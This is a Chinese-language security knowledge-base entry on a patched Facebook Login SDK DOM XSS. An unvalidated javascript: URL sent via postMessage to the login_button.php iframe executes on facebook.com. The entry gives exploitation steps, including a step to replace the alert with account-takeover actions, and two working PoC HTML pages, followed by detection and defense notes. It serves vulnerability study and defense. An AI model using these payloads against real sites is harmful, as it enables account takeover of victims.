---
id: web-generic-xss-facebook-login-sdk-postmessage-javascript-url-window-open
title: Facebook Login SDK 代理 iframe 的 postMessage 注入 javascript 伪协议 URL：login_button 未校验 window.open 目标导致 facebook.com 域 DOM XSS 与一键账户接管
type: scenario
domain: web
path: web/generic/xss
technique: facebook-login-sdk-postmessage-javascript-url-window-open
tags:
- xss
- dom-xss
- postmessage
- facebook
- login-sdk
- window-open
- javascript-uri
- account-takeover
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-09'
updated: '2026-12-09'
verification:
  verified_by: verifier-V1012
  verified_at: '2026-12-09T21:58:37+08:00'
  notes: '已对照原文与 1/1 张截图核对：截图为 login_button 处理代码（i = b.call 与 i.url.replace(/cbt=.../) + window.open(i.url, i.id, buildPopupFeatureString)），postMessage payload 结构、javascript: 伪协议、popup/iframe 两种投递、isFacebookURI 修复与 PLATFORM__INVALID_URL、一键账户接管与 2 万美元赏金均一致；已修正 postMessage 源校验表述，并把失效关联链接 web-generic-oauth-postmessage-oauth-code-theft-sso-bind-xxe 修正为实际存在的 web-generic-oauth-postmessage-code-theft-sso-bind-xxe；原文无版本区间未设 affected_versions；未执行 PoC'
url: /docs/web/generic/xss/web-generic-xss-facebook-login-sdk-postmessage-javascript-url-window-open/
draft: false
kb_aliases:
- Facebook DOM XSS
- login_button.php XSS
- xdArbiterHandleMessage
- Facebook Login SDK XSS
- $20000 Facebook XSS
---

## 一句话结论

Facebook Login SDK 的 JavaScript 会创建 `login_button.php` 代理 iframe 并用 `postMessage(..., '*')` 发送初始化 payload，其中 `call.url` 在按钮点击时被直接交给 `window.open()` 且没有协议/域名校验；攻击者页面嵌入该 iframe（或弹出后 postMessage）并把 `url` 设为 `javascript:alert(document.domain);`，受害者点击 "Continue with Facebook" 时脚本就在 facebook.com 源上执行，构成 facebook.com 域 DOM XSS，可一键完成账户接管（原文为 2 万美元赏金案例）。

## 原理

- **SDK 的代理 iframe**：Facebook Login SDK for JavaScript 创建一个跨域通信代理 iframe `https://www.facebook.com/v6.0/plugins/login_button.php?...&sdk=joey`，用于渲染 "Continue with Facebook" 按钮并处理点击后的 OAuth 弹窗。
- **postMessage 初始化**：SDK 向 iframe 发送形如 `{"xdArbiterHandleMessage":true,"message":{"method":"loginButtonStateInit","params":JSON.stringify({'call':{'id':'INT_ID','url':'https://www.facebook.com/v7.0/dialog/oauth?...','size':{...},'dims':{...}}})},"origin":"APP_DOMAIN"}` 的消息，targetOrigin 为 `*`（任意源可达）。
- **未校验的导航 sink**：代理 iframe 解析 `params` 后，在按钮点击时执行 `i.url = i.url.replace(/cbt=\d+/, "cbt=" + a); a = window.open(i.url, i.id, b("buildPopupFeatureString")(i));`——`i.url` 完全来自 postMessage 内容，没有 url/scheme 白名单，因此 `javascript:` 伪协议被接受，`window.open('javascript:...')` 会在 iframe 的源（facebook.com）上求值。
- **入口可达性**：`login_button.php` 端点缺少 `X-Frame-Options`/CSP `frame-ancestors`，攻击者页面可直接 `<iframe src=...>` 嵌入；也可 `window.open` 打开后用 `opener.postMessage` 投递同样的消息。投递时 targetOrigin 为 `'*'`，且接收端未校验 `event.origin`，因此攻击者源的消息能被代理 iframe 接受。
- **为什么能形成账户接管**：XSS 在 facebook.com 域执行，攻击者可读取同源登录态/代受害者发起 OAuth 或调用需要 facebook.com 源的接口；攻击者只需诱导受害者点击页面上的 "Continue with Facebook" 按钮（一键交互）。
- **修复**：Facebook 在消费 `params` 时增加 `isFacebookURI(new URI(c.call.url))` 这类 facebook.com 域名/模式校验，非法 URL 改写为错误页（`PLATFORM__INVALID_URL`），不再把任意 scheme 交给 `window.open`。

## 触发条件

- 第三方站点集成 Facebook Login SDK（使用 `login_button.php` 代理 iframe 的 v6.0/v7.0 等版本），或攻击者可自行加载该 iframe 端点。
- 攻击者可控页面能嵌入/弹出该 iframe 并执行 postMessage（端点无 X-Frame-Options/CSP frame-ancestors）。
- 受害者在攻击者页面点击 "Continue with Facebook"（一键交互），且其浏览器已登录/可登录 Facebook。
- 目标 SDK 版本未包含对 `call.url` 的 facebook.com URI 校验（修复前）。

## 利用步骤

1. 确认目标使用的 Facebook Login SDK 会创建 `login_button.php` 代理 iframe，并抓取 SDK 发送的 `loginButtonStateInit` 消息格式（含 `call.url/id/size/dims`）。
2. 构造攻击页面：嵌入 iframe（onload 后 postMessage）或 `window.open` 弹出后用 `opener.postMessage` 发送消息。
3. 把消息里的 `call.url` 改为 `javascript:alert(document.domain);`（`origin` 字段可任意，接收端不校验来源）。
4. 诱导受害者点击页面上的 "Continue with Facebook" 按钮；`window.open` 在 facebook.com 源执行恶意的 `javascript:` URL。
5. 替换 alert 为实际的账户接管动作（读取/转发登录态、发起敏感 OAuth 流程等）。
6. 验证修复后行为：SDK 会把非 facebook.com 的 URL 替换为 `PLATFORM__INVALID_URL` 错误页而不执行。

## PoC

Pop-up 方式（原文）：

```html
<script>
var opener = window.open("https://www.facebook.com/v6.0/plugins/login_button.php?app_id=APP_ID&auto_logout_link=false&button_type=continue_with&channel=REDIRECT_URL&container_width=734&locale=en_US&sdk=joey&size=large&use_continue_as=true","opener","scrollbars=no,resizable=no,status=no,location=no,toolbar=no,menubar=no,width=500,height=1");
setTimeout(function(){
  var message = {"xdArbiterHandleMessage":true,"message":{"method":"loginButtonStateInit","params":JSON.stringify({'call':{'id':'123','url':'javascript:alert(document.domain);','size':{'width':10,'height':10},'dims':{'screenX':0,'screenY':23,'outerWidth':1680,'outerHeight':971,'screenWidth':1680}}})},"origin":"ORIGIN"};
  opener.postMessage(message, '*');
}, 4000);
</script>
```

iframe 方式（原文，端点无 X-Frame-Options）：

```html
<script>
function fbFrameLoaded() {
  var iframeEl = document.getElementById('fbframe');
  var message = {"xdArbiterHandleMessage":true,"message":{"method":"loginButtonStateInit","params":JSON.stringify({'call':{'id':'123','url':'javascript:alert(document.domain);','size':{'width':10,'height':10},'dims':{'screenX':0,'screenY':23,'outerWidth':1680,'outerHeight':971,'screenWidth':1680}}})},"origin":"ORIGIN"};
  iframeEl.contentWindow.postMessage(message, '*');
}
</script>
<iframe id="fbframe" src="https://www.facebook.com/v6.0/plugins/login_button.php?app_id=APP_ID&auto_logout_link=false&button_type=continue_with&channel=REDIRECT_URL&container_width=734&locale=en_US&sdk=joey&size=large&use_continue_as=true" onload="fbFrameLoaded(this)"></iframe>
```

## 变体与关联

- 变体：不嵌入 iframe 而是直接 `window.open` 打开代理页，再通过 `opener` 方向 postMessage，规避对方页面的 frame 限制差异。
- 变体：`call.url` 可换成 `data:`/其他可执行 scheme（取决于 `window.open` 与浏览器对顶层导航的限制）。
- 关联：[[web-generic-xss-data-iframe-postmessage-innerhtml]]（同为 postMessage 接收端不校验来源/内容导致 DOM XSS，但 sink 是 innerHTML）；[[web-generic-xss-dom-js-scheme-navigation-sink]]（同为 javascript: 伪协议导航 sink，入口是查询参数而非 postMessage）；[[web-generic-oauth-postmessage-code-theft-sso-bind-xxe]]（postMessage 消息通道被滥用窃取 OAuth 凭据的同类入口）。
- 边界：现代浏览器对 `window.open('javascript:...')` 的顶层导航限制取决于上下文与用户手势，利用需保持“用户点击按钮”的交互前提。

## 检测与防御

- 检测：postMessage 监听端是否存在 `event.origin` 校验、消息内容是否把 URL 直接交给 `window.open`/`location`；第三方 SDK 的 `loginButtonStateInit` 类消息中 `url` 出现 `javascript:`/`data:` scheme；`login_button.php` 响应缺少 X-Frame-Options/CSP frame-ancestors。
- 防御：SDK/代理端校验 `call.url` 的 scheme 与域名（只允许 facebook.com 的 https URI，如修复中的 isFacebookURI）；postMessage 接收端校验 `event.origin` 并避免 `'*'`；`window.open`/导航前做协议白名单；iframe 增加 X-Frame-Options/CSP frame-ancestors；第三方站点及时升级 Facebook SDK。
